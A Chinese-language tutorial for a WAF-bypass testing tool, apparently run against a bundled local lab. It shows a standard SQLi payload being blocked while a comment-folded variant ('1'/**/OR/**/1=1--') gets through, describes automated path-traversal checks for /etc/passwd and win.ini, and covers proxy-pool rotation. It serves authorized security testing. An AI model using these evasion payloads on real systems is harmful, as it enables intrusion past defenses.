# Web 工作台跟练案例

适用版本：`0.23.0`

该案例使用项目自带的授权本地靶场，完整演示：

1. 正常请求基线。
2. 轻量 ML WAF 指纹识别。
3. 标准 SQLi 被拦截。
4. 注释折叠变体穿过 WAF。
5. 后端实际响应和严格验证结果。

## 1. 启动本地靶场

打开三个终端，都在项目根目录执行。

终端 1，启动测试应用：

```powershell
python demo\app.py
```

终端 2，启动轻量 ONNX WAF：

```powershell
python demo\ml_waf_proxy.py
```

终端 3，启动 Web 工作台：

```powershell
python -m fuckwaf dashboard
```

终端 3 会输出：

```text
READY url=http://127.0.0.1:63395/?token=... port=63395
```

浏览器打开该地址。端口和令牌以你实际终端输出为准。

## 2. 先看正常基线

在“URL”页签填写：

```text
http://127.0.0.1:19082/product?id=1
```

操作：

1. 请求方法选择 `GET`。
2. 点击 URL 右侧的搜索按钮。
3. 等“参数名”自动变成 `id`。
4. 测试模式选择“指纹识别”。
5. 勾选“目标已获授权”。
6. 点击“启动”。

预期结果：

```text
基线响应 HTTP 200
body: id=1 name=Apple price=10
WAF 指纹：轻量 ML / ONNX WAF
```

这时只证明目标正常可达，并识别到 ML WAF，不代表漏洞。

### 2.1 自动规划并验证路径穿越

如果本地雷池代理了同一个演示应用，也可以直接对：

```text
http://192.168.81.130:18080/file?name=safe.txt
```

执行自动流程：

1. 测试模式选择“智能检测”。
2. Payload 类型保持“自动规划”。
3. Payload、Marker 和参数名全部留空。
4. 勾选授权并点击“开始测试”。

工具会自动规划：

```text
路径穿越 / name
反射型 XSS / name
```

路径穿越命中后立即停止，并返回：

```text
自动验证确认 1 个漏洞
WAF：长亭雷池 SafeLine
路径穿越 / name：VERIFIED
```

自动 Oracle 会检查 Linux `/etc/passwd` 和 Windows `win.ini` 等常见文件 Marker，不会仅凭 HTTP 200 判定成功。

## 3. 查看标准 SQLi 被拦截

直接用浏览器访问：

```text
http://127.0.0.1:19082/product?id=1%27%20OR%201%3D1--
```

预期响应：

```http
HTTP 403
{"block": true, "reason": "ml classifier attack", "probability": 0.619969}
```

这说明阳性对照被 WAF 拦截，是后续判断绕过是否有效的参照。

## 4. 在 Web 工作台测试注释折叠变体

回到工作台，保持 URL：

```text
http://127.0.0.1:19082/product?id=1
```

操作：

1. 测试模式选择“直接发送”。
2. 参数名填 `id`。
3. Payload 类型选择 `SQLi`。
4. Payload 填：

```text
1'/**/OR/**/1=1--
```

5. Marker 填 `OR`。这个演示用响应中会出现的字符串作为可观察标记；正式测试应换成语义正确且足够独特的 Marker。
6. WAF 策略选择“自动识别”。
7. HTTP 选择 `HTTP/1.1`。
8. 请求间隔填 `0.1`，超时填 `6`。
9. 勾选授权并点击“启动”。

工具会依次发送正常基线、阳性对照和多种策略变体。

实时事件里会同时出现：

```text
HTTP 200 正常基线
HTTP 403 ML 模型拦截
HTTP 500 注释折叠变体到达后端
```

点击一条 `PASSED_UNCONFIRMED / HTTP 500` 事件，再打开“响应”页签。

“响应”页会保存本次任务的全部交换记录。点击任意记录，会同时展开原始请求包和响应包；顶部还可以按“全部 / 拦截 / 放行”筛选。

预期看到：

```http
HTTP 500 Internal Server Error

SQL error: unrecognized token: "'/**/OR/**/1=1--"
```

最终结果通常包含：

```text
waf_profile_name: 轻量 ML / ONNX WAF
waf_bypassed: true
backend_observed: true
verified: false
```

任务结束后，工作台会自动打开“结果”页，并显示：

- 中文结论。
- 关键证据。
- 如何解读。
- 建议下一步。
- 原始结果 JSON 和证据文件路径。

## 5. 结果怎么理解

`waf_bypassed: true`

说明当前这一条变体没有被 WAF 识别为攻击并拦截。

`backend_observed: true`

说明 Payload 已经进入后端处理流程，并在响应中留下了可见结果。

`verified: false`

说明还不能认定 SQL 注入已经成功利用。这里后端返回的是 SQL 语法错误，只能证明 WAF 与后端对请求的理解存在差异。

要确认可利用性，还需要：

- SQL true/false 差分。
- 保证语法正确的 UNION 查询。
- 时间盲注或带外验证。
- 多次重复得到稳定结果。

这正是 FuckWaf 不把 HTTP 200 或“没有 403”直接当成漏洞成功的原因。

## 6. 导入 Burp/Yakit 请求

选择“原始 HTTP”，粘贴类似请求：

```http
GET /product?id=1 HTTP/1.1
Host: 127.0.0.1:19082
User-Agent: Mozilla/5.0
Connection: close

```

然后：

1. 协议选择 `HTTP`。
2. 点击搜索按钮解析参数。
3. 确认参数名是 `id`。
4. 选择测试模式、Payload 和授权确认。
5. 点击启动。

从 Burp 或 Yakit 选择“Copy as cURL”时，也可以切换到“cURL”页签直接粘贴。

## 7. 使用代理池

进入左侧“代理池”，填写：

```text
http://127.0.0.1:8080
socks5://127.0.0.1:1080
```

操作：

1. 点击“连通性检查”。
2. 确认端口可连接。
3. 点击“应用到测试”。
4. 回到工作台。
5. 在“高级配置”启用当前代理池。
6. 选择轮询或随机。
7. 启动新任务。

每个响应记录都会显示实际使用的代理。带用户名密码的代理不会在界面中显示密码。

## 8. 查看报告文件

任务完成后打开“结果”页签，可以看到：

- `send-report.json`
- `send-report.md`
- `request-attack.http`
- `response-attack.http`
- 阳性对照请求和响应

这些文件位于终端输出中显示的 `web-runs/` 目录下，已经加入 `.gitignore`，不要提交到公开仓库。
